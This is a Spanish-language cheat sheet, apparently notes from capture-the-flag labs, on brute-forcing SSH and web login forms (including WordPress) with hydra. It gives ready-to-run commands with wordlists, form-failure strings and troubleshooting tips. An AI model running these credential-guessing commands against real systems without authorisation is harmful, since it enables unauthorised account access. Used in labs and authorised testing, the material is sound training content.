# Hydra — fuerza bruta

Fuerza bruta con hydra contra SSH y formularios web.

## 1. Fuerza bruta SSH con hydra

Con lista de usuarios y diccionario de contraseñas:

```
hydra -L usuarios.txt -P /usr/share/wordlists/rockyou.txt ssh://<IP>
```

Con un solo usuario y una sola contraseña (ataque dirigido):

```
hydra -L usuarios.txt -p abuelacalientalasopa ssh://<IP>
```

Con una sola contraseña y lista de usuarios (patrón descubierto en la web, por ejemplo `fuerzabrutaXXXX`):

```
hydra -l help@support.thm -P /usr/share/wordlists/rockyou.txt ssh://<IP>
```

- `-L` → archivo con usuarios (uno por línea).
- `-l` → un solo usuario.
- `-P` → archivo con contraseñas.
- `-p` → una sola contraseña.
- `-t 4` → número de hilos (bajarlo si el servidor corta conexiones).

## 2. Fuerza bruta de un formulario web

```
hydra -l <usuario> -P /usr/share/wordlists/rockyou.txt <IP> http-post-form "/:email=^USER^&password=^PASS^:F=Invalid credentials"
```

Estructura de `http-post-form`:

```
/<ruta>:<parametros>=^USER^&<param>=^PASS^:<cadena de fallo>
```

- `^USER^` y `^PASS^` → se sustituyen por cada intento.
- `F=Invalid credentials` → cadena que aparece cuando el login falla; si no la pones, hydra marca falsos positivos.

Con lista de usuarios (uno por línea) y sin guardar resultados intermedios (`-I`), como en **Domino**:

```
hydra -L usuarios.txt -P /usr/share/wordlists/rockyou.txt <IP> http-post-form \
  '/index.php:username=^USER^&password=^PASS^:Invalid credentials' -I
```

- `-L` → archivo con usuarios (frente a `-l`, que es un solo usuario).
- `-I` → no crea el fichero de resultados intermedios (evita reanudar por error una ejecución anterior).

### Variante HTTPS + error con espacios (WordPress en español)

Si la cadena de fallo contiene **espacios/acentos** (`Datos de acceso no válidos`), hydra da `optional parameters must have the format X=value`. Solución: usar el **redirect** como flag en vez del mensaje:

```
hydra -l <usuario> -P <wordlist> <dominio> https-post-form \
  "/wp-login.php:log=^USER^&pwd=^PASS^&wp-submit=Log+In&testcookie=1:Datos de acceso no válidos:F=Location" -s 443 -t 4
```

> Si hydra sigue fallando, usar XML-RPC (`Wpscan.md` §4) o script Python propio con `requests` — más control y sin dependencia del parser de hydra.
